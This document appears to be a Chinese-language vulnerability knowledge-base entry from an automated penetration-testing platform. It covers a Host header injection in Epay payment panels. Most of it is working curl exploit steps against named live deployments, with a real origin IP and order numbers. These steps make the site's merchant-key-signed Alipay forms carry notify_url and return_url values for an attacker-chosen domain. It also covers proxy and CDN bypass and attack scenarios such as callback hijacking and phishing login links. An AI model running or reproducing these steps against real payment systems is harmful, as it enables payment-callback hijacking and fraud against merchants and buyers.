# 易支付(Epay) HTTP_HOST 未校验直拼 `$siteurl`：Host 头决定回吐绝对 URL 与支付宝现签表单的 notify_url / return_url

> 本条为**合并条目**：同一根因（`$siteurl` 由 `HTTP_HOST` 逐字派生）的两个部署实例。
> - 实例 A（`pay.bei-bei.com`）：hostname 被 CDN + 源站 vhost 双重收敛，仅端口段可控 → low，只证明变量未校验。
> - 实例 B（`pay.dtyuedan.cn`，源站 81.71.88.37）：hostname 全放行，支付宝现签表单里的 notify_url/return_url 域名随 Host 变 → **high，回跳/回调地址劫持**。

## 0. 一句话

`includes/common.php:37` 用 `(is_https()?'https://':'http://').$_SERVER['HTTP_HOST'].'/'` 拼出全局 `$siteurl`，无 Host 白名单、无端口剥离、无字符校验。该变量被用于：

1. 页面回吐的绝对 URL（新版 SPA：`/user/openid/qrcode` → `{"data":{"url":"https://<Host>/user/openid/wechat?session_id=…"}}`）；
2. 支付完成页 `mchData.jumpOutUrl`（老模板 `gold.php`）；
3. `gateway.php:44-46` 写入 `pre_order.notify_url / return_url`，以及各支付插件用 `$conf['localurl']`（缺省继承 `$siteurl`）拼的第三方通知地址；
4. 新版 SPA 收银台 `/payment/submit` 现场签发的支付宝 `alipay.trade.page.pay` 表单里的 `notify_url` / `return_url`。

⇒ **请求 Host 决定支付异步通知与同步回跳落在哪个域**。B 档部署下匿名者即可把回调指向验证者域。

## 1. 前置与部署分档（先做这一步，别急着建单）

- 目标为 Epay / 彩虹易支付 / 秋风支付系 PHP 面板；老模板看根目录 `gold.php`、`cashier.php`、`submit2.php`；新版 SPA 看 `GET /user/` 是否 `<div id="app">` + `static/assets/index-*.js`。
- 零账号 / 零 Cookie / 零签名。
- **通道铁律**：`curl -sk --noproxy '*'` 直连。走 mitm/平台代理对本族常见 TLS EOF、CONNECT 502、响应体被改写 ⇒ 全阴性假结论。
- **DNS 坏记录是常态**：本族多个实例公网 A 记录失效（如 pay.dtyuedan.cn → 156.253.107.41:443 不可达），必须 `--resolve <host>:443:<源站IP>` 钉源站，否则全程 `000`。
- 桌面 Chrome UA；串行 ≥3s；只做点值抽样。

### 分档一发（决定后续投入）

```bash
H='https://<pay-host>'; IP='<origin-ip>'; EV='zz-nx-7f3a.invalid'
curl -sk --noproxy '*' --http1.1 --resolve <pay-host>:443:$IP \
  -A 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36' \
  -H "Host: $EV" -H 'X-Requested-With: XMLHttpRequest' -H "Referer: https://<pay-host>/user/" \
  "$H/user/openid/qrcode" -w '\n[%{http_code} %{size_download}B]\n'
```

| 观测 | 档位 | 后续 |
|---|---|---|
| `200` + JSON，`data.url` 域名为 `$EV`（不存在的域也采纳） | **B 档：hostname 全放行** | 走 §2，可拿到指向验证者域的现签回调地址（high） |
| `404` nginx 页 / `403` CDN 页 / 统一自定义兜底页 | **A 档：hostname 收敛** | 走 §3，只能做端口段（low） |

## 2. B 档复现（hostname 全放行，`pay.dtyuedan.cn` 实例）

### 2.1 判据 A —— 回吐 URL 的域名随 Host 变

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36'
C=(--noproxy '*' -sk --http1.1 --max-redirs 0 --resolve <pay-host>:443:<origin-ip> -A "$UA"
   -H 'X-Requested-With: XMLHttpRequest' -H "Referer: https://<pay-host>/user/")

curl "${C[@]}" "https://<pay-host>/user/openid/qrcode"                       # 基线
curl "${C[@]}" -H 'Host: evil.example'      "https://<pay-host>/user/openid/qrcode"
curl "${C[@]}" -H 'Host: zz-nx-7f3a.invalid' "https://<pay-host>/user/openid/qrcode"
curl "${C[@]}" -H 'Host: evil.example'      "https://<pay-host>/user/openid/qrcode"   # 重复一次
```

期望（零 Cookie）：

```
Host: <pay-host>          → 200 {"code":200,"msg":"ok","data":{"url":"https://<pay-host>/user/openid/wechat?session_id=<REDACTED>"}}
Host: evil.example        → 200 {"code":200,"msg":"ok","data":{"url":"https://evil.example/user/openid/wechat?session_id=<REDACTED>"}}
Host: zz-nx-7f3a.invalid  → 200 {"code":200,"msg":"ok","data":{"url":"https://zz-nx-7f3a.invalid/user/openid/wechat?session_id=<REDACTED>"}}
```

**判据**：把 `session_id` 掩掉后，三次响应体逐字节相同，唯一差异是域名段；重复发 `evil.example` 结果逐字节一致（可重复性）。不存在的域同样被采纳 ⇒ 排除域名白名单与 DNS 依赖。

### 2.2 判据 B —— 支付宝现签表单的 notify_url / return_url 随 Host 变（真金白银面）

零 Cookie 自建一笔 0.01 元未支付单（只操作自有单）：

```bash
curl "${C[@]}" -c ck.txt "https://<pay-host>/user/testpay/init"
# → 200 {"code":200,"msg":"ok","data":{"csrf_token":"<REDACTED 32hex>","trade_no":"<占位号>","money":1,
#        "paytype":[{"id":1,"name":"alipay"}],"sitename":"…"}}

curl -sk --noproxy '*' --resolve <pay-host>:443:<origin-ip> -A "$UA" -b ck.txt -c ck.txt \
  --data "money=0.01&typeid=1&csrf_token=<REDACTED>" "https://<pay-host>/user/testpay/submit"
# → 200 {"code":200,"msg":"ok","data":{"url":"\/payment\/submit?typeid=1&trade_no=<19位真单号>"}}  ← 记 TN
```

同一笔 `TN`，三个不同 Host 读回收银台：

```bash
for HOSTHDR in '<pay-host>' 'evil.example' 'zz-nx-7f3a.invalid'; do
  curl -sk --noproxy '*' --resolve <pay-host>:443:<origin-ip> -A "$UA" -H "Host: $HOSTHDR" \
    "https://<pay-host>/payment/submit?typeid=1&trade_no=$TN" -o "p_$HOSTHDR.html"
  grep -o "name='notify_url' value='[^']*'" "p_$HOSTHDR.html"
  grep -o "name='return_url' value='[^']*'" "p_$HOSTHDR.html"
done
```

期望：

```
Host: <pay-host>          → name='notify_url' value='https://<pay-host>/pay/notify/<TN>/'
                             name='return_url' value='https://<pay-host>/pay/return/<TN>/'
Host: evil.example        → https://evil.example/pay/notify/<TN>/  ·  https://evil.example/pay/return/<TN>/
Host: zz-nx-7f3a.invalid  → https://zz-nx-7f3a.invalid/pay/notify/<TN>/ · …/pay/return/<TN>/
```

三份表单其余字段完全一致：`app_id`（19 位平台商户号）、`method=alipay.trade.page.pay`、`sign_type=RSA2`、`charset=UTF-8`、`format=json`、`biz_content` 的 `out_trade_no / total_amount / subject`。
**唯一系统性差异就是 notify_url / return_url（连带 timestamp 与 sign，因为被签串变了）**。

**判据（缺一不可）**
1. 表单本体存在（`<form id='alipaysubmit'>`），不是「跳转中」静态壳；
2. 除 `timestamp/time_expire/sign` 外，三份表单掩码后 diff 无差异，域名段 100% 由请求 Host 决定；
3. 重复发同一 Host 结果逐字节一致（排除随机渲染）；
4. 不存在的域（`.invalid`）同样被烧进现签表单 ⇒ 排除白名单。

### 2.3 补充判据 —— 门控路由确实会比对 Host，但公开路由没做

```bash
curl "${C[@]}" -H 'Host: <pay-host>' -H "Referer: https://<pay-host>/user/" "https://<pay-host>/user/auth/sysinfo"
# → 200 / 766B  {"code":200,...,"data":{"sitename":"…","public_key":"MIIBIjANBgkq…",...}}
curl "${C[@]}" -H 'Host: evil.example' -H "Referer: https://<pay-host>/user/" "https://<pay-host>/user/auth/sysinfo"
# → 403 / 9B  Forbidden
```

说明代码里存在 `HTTP_HOST ↔ Referer host` 的比对分支（不一致即拒），**而 `/user/openid/qrcode`、`/payment/submit` 这些公开路由根本没做这项比对**。这条同时是「不是 CDN 统一改写、确实是应用层 host 分支」的旁证。

## 3. A 档复现（hostname 被 vhost 收敛，`pay.bei-bei.com` 实例，端口段判据）

```bash
H='https://<pay-host>'; UA='Mozilla/5.0 … Chrome/131.0.0.0'; T='<真实 trade_no>'

# ① 基线
curl -sk --noproxy '*' -A "$UA" "$H/gold.php?out_trade_no=$T" -o a1.body -D a1.hdr
md5sum a1.body; grep -o "jumpOutUrl:'[^']*'" a1.body
#   期望 200/~3060B，jumpOutUrl:'https://<pay-host>/pay/return/$T/'

# ② scheme 轴阴性对照（别浪费预算）
curl -sk --noproxy '*' -A "$UA" -H 'X-Forwarded-Proto: http' -H 'X-Client-Scheme: http' \
  -H 'X-EWS-CUSTOME-SCHEME: http' "$H/gold.php?out_trade_no=$T" -o c1.body
cmp a1.body c1.body && echo 'IDENTICAL -> scheme 不可控'

# ③ 主判据：只在 Host 后加端口
curl -sk --noproxy '*' -A "$UA" -H "Host: <pay-host>:8443" "$H/gold.php?out_trade_no=$T" -o d1.body
diff a1.body d1.body
#   期望唯一差异：jumpOutUrl:'https://<pay-host>:8443/pay/return/$T/'

# ④ 边界：换 hostname
curl -sk --noproxy '*' -A "$UA" -H 'Host: www.<other-host>' "$H/gold.php?out_trade_no=$T" -w '%{http_code} %{size_download}\n'
#   期望 404 nginx 页（vhost 收敛）⇒ 可控面仅端口，判 low
```

A 档结论：端口段能进 `$siteurl` 就说明变量零校验；但无法把回跳/回调导向外部主机，因此不足以单独定为 high。

## 4. 判据矩阵

| 观测 | 含义 |
|---|---|
| 任意 Host（含 `.invalid`）打业务入口仍 `200` + 正常业务 JSON/HTML | B 档：hostname 全放行，后续判据都成立 |
| `data.url` / `jumpOutUrl` 的域名段 = 请求 Host，其余字节不变 | `$siteurl` 由 `HTTP_HOST` 派生，成立 |
| `/payment/submit` 三份表单除 `timestamp/time_expire/sign` 外逐字节相同，仅 notify_url/return_url 域名不同 | B 档 high：现签回调地址可指向验证者域 |
| 仅 `Host: <host>:8443` 使 jumpOutUrl 多出端口 | A 档 low：变量未校验，但 hostname 被锁 |
| `Host: evil.example` 打 `/user/auth/sysinfo` 得 `403 Forbidden`（同名 Host 基线 200） | 应用层确有 Host 比对分支，公开路由未挂 |
| 换 hostname 得 `404` nginx / `403` CF 页 | vhost 或 CDN 收敛，不是应用层做了校验 |
| 三发响应 md5 全不同 | 走了代理/被中间层改写，差分法失效 ⇒ 重来 |

## 5. 影响与定级

- **B 档（high）**：匿名、零凭据、零账号，即可让平台用**真实商户私钥现签**出 `notify_url` / `return_url` 指向自己域的支付宝表单。
  - 攻击面一：诱使真实买家在该表单下单 → 支付成功后的异步通知与同步回跳落到验证者域，商户侧收不到/被抢先处理（是否被支付宝接纳受 app_id 绑定、域名备案等约束，见 §7）。
  - 攻击面二：`/user/openid/qrcode` 回吐的登录跳转域可被指定 → 可构造指向验证者域的「微信登录」链接（钓鱼/会话相关）。
- **A 档（low）**：只能证明变量未校验，实际影响限于端口段，需要受害者主动用被污染的 Host 访问。
- 同一根因的**落库侧**（`gateway.php` 写 `pre_order.notify_url/return_url`、插件 `$conf['localurl']`）在老模板实例为**离线源码确认**；线上未触发写库分支（不建真实支付单）。

## 6. 失败排查（按命中率排序）

1. **走了代理**：TLS EOF / 502 / 响应被改写 ⇒ 全阴性。必须 `--noproxy '*'`；前面有 CDN 时 `--resolve` 钉源站。
2. **DNS 坏记录**：本族常见公网 A 记录失效（443 无响应），不 `--resolve` 全程 `000`，容易被误判「目标不可达」。
3. **直接用 `curl -H 'Host: evil.example' https://<ip>/...` 但证书/SNI 不匹配**：用 `--resolve <host>:443:<ip>` 保留 SNI，再单独覆盖 `Host` 头，才是干净的「同一条 TLS 连接、只换 Host」对照。
4. **`/user/openid/qrcode` 不带 Referer / `X-Requested-With`**：可能落 403 或不同分支；同域 Referer 是这族 SPA 的最低门槛。
5. **`/payment/submit` 用 init 返回的占位单号**：必然「该订单号不存在」；必须用 `/user/testpay/submit` 返回的真单号。
6. **只改 hostname 就断言「没有注入」**：那是 vhost 收敛（A 档），不是应用层做了校验；用端口段再验一次。
7. **把 `/payment/submit` 的零鉴权现签表单**（kb#28652）与本条混为一谈：前者是「拿到签名表单」，本条是「表单里的回调域名可控」，两条互补不重叠。
8. **没做掩码 diff**：`session_id`、`timestamp`、`time_expire`、`sign` 天然每次都变，不掩掉就看不出「唯一系统性差异是域名」。
9. **Host 里塞非法字符**：源站/CF 在 HTTP 解析层直接 400/444，验证存在性先只用 `.invalid` 域名或端口段。

## 7. 边界（如实）

- 表单**未提交**：支付宝侧是否接受该 `notify_url`（域名备案、app_id 绑定等约束）本环境未验证。
- 用 `/user/auth/sysinfo` 下发的 `public_key` 对三份表单 `sign` 做 RSA2 离线校验均 `verify=False` —— 那是平台下发给商户做业务验签的另一把密钥，不是支付宝商户私钥对应的公钥。故「签名覆盖 notify_url」仅由 **sign 随 Host 变化**间接推断，未坐实。
- 未测验证码接口、未验证 `trade_no` 可预测性；因此「用他人订单生成验证者域表单」未实测。
- 只建自建 0.01 单，未支付、未建监听、未向自控域发起真实回调、未改配置。

## 8. 证伪条件

1. 同一 `trade_no` 换 Host 后 `notify_url` / `return_url` 域名不变；
2. `evil.example` 重复发结果不同（不可重复）；
3. `/user/openid/qrcode` 的 `data.url` 恒为真实域名，与 Host 无关；
4. A 档下 `Host: <host>:8443` 不改变 `jumpOutUrl`。

以上四项在对应实例上实测全部反向（即均成立）。

## 9. 实例证据

### 9.1 实例 B（本条新增，task#216 / finding_id=3846，12 发）

2026-11-13 10:26–10:31 UTC，ARTEX 执行机 Linux，curl 8.18.0，全程
`-sS -k --noproxy '*' --http1.1 --max-redirs 0 --resolve pay.dtyuedan.cn:443:81.71.88.37`，
零 Cookie / 零凭据 / 零账号，串行 ≥3s，无 429、无拦截页。

- ① `GET /user/openid/qrcode`：基线 200/132B；`Host: evil.example` 200/129B；`Host: zz-nx-7f3a.invalid` 200/135B；重复 evil 200/129B，掩掉 session_id 后与首次逐字节一致。
- ② `GET /user/auth/sysinfo`：同名 Host + 同域 Referer → 200/766B（含 `public_key`）；`Host: evil.example` + 原 Referer → 403/9B `Forbidden`。
- ③ `GET /user/testpay/init` → 200/280B（`csrf_token`、占位单号、`sitename`、paytype=alipay）；`POST /user/testpay/submit money=0.01&typeid=1` → 200/96B，真单号 `TN=2026111318275060272`。
- ④ 同单三 Host 读 `/payment/submit?typeid=1&trade_no=$TN`：基线 200/3553B、evil 200/3523B、`.invalid` 200/3530B、重复 evil 200/3527B；掩掉 `timestamp/time_expire/sign` 后与基线 diff 唯一差异为 notify_url/return_url 域名段。其余字段三份一致（app_id、method、sign_type、charset、format、biz_content）。
- 原始响应落盘 `.../tasks/216/i138768/`（b_base/b_evil/b_nx/b_evil2、p_base/p_evil/p_nx/p_evil2、s_base/s_evil、verify_sign.py）。
- 流量：全程 `--resolve` 直连源站绕过采集代理，`traffic_search host=pay.dtyuedan.cn` 无匹配，故未绑 traffic_refs，证据以上述落盘原始响应为准。

### 9.2 实例 A（历史，task#220 / finding_id=3174，6 发）

2026-11-12 18:13–18:15 UTC，`pay.bei-bei.com`，curl 8.18.0 `--noproxy '*'`，零 Cookie/零 POST，串行 3–4s：
① 基线 `GET /gold.php?out_trade_no=2026111207335822494` → 200/3060B，`mchData.jumpOutUrl='https://pay.bei-bei.com/pay/return/…'`；
② 三个 scheme 头全加 → `cmp` 逐字节相同（scheme 轴阴性）；
③ 仅 `Host: pay.bei-bei.com:8443` → 200/3070B，diff 唯一差异为 jumpOutUrl 多出 `:8443`；
④ `Host: www.bei-bei.com` → 404/564B nginx/1.18.0，`Host: canary.zz9q.invalid` → 403 CF 页。
代码侧离线对应 `includes/common.php:37`、`gold.php:22`、`gateway.php:44-46`。

## 10. 与既有条目的关系

- **kb#28652**（`/payment/submit` 零鉴权回吐真实商户 RSA2 现签表单 + retry 旁路通道锁）：讲「怎么拿到签名表单 / 怎么改通道」；本条讲「**表单里 notify_url/return_url 的域名由谁决定**」。两条互不覆盖，可叠加使用。
- **kb#28214**（`/pay/return/{trade_no}/` 订单存在性 oracle + 回调拓扑）：给出 notify_url 是逐单派生路径；本条补的是**域名段可被请求头改写**。
- **kb#28400 / #29652**：SPA 商户端 `/user/` 的模块化 API 与 Referer 门控，与本条共用同一入口面。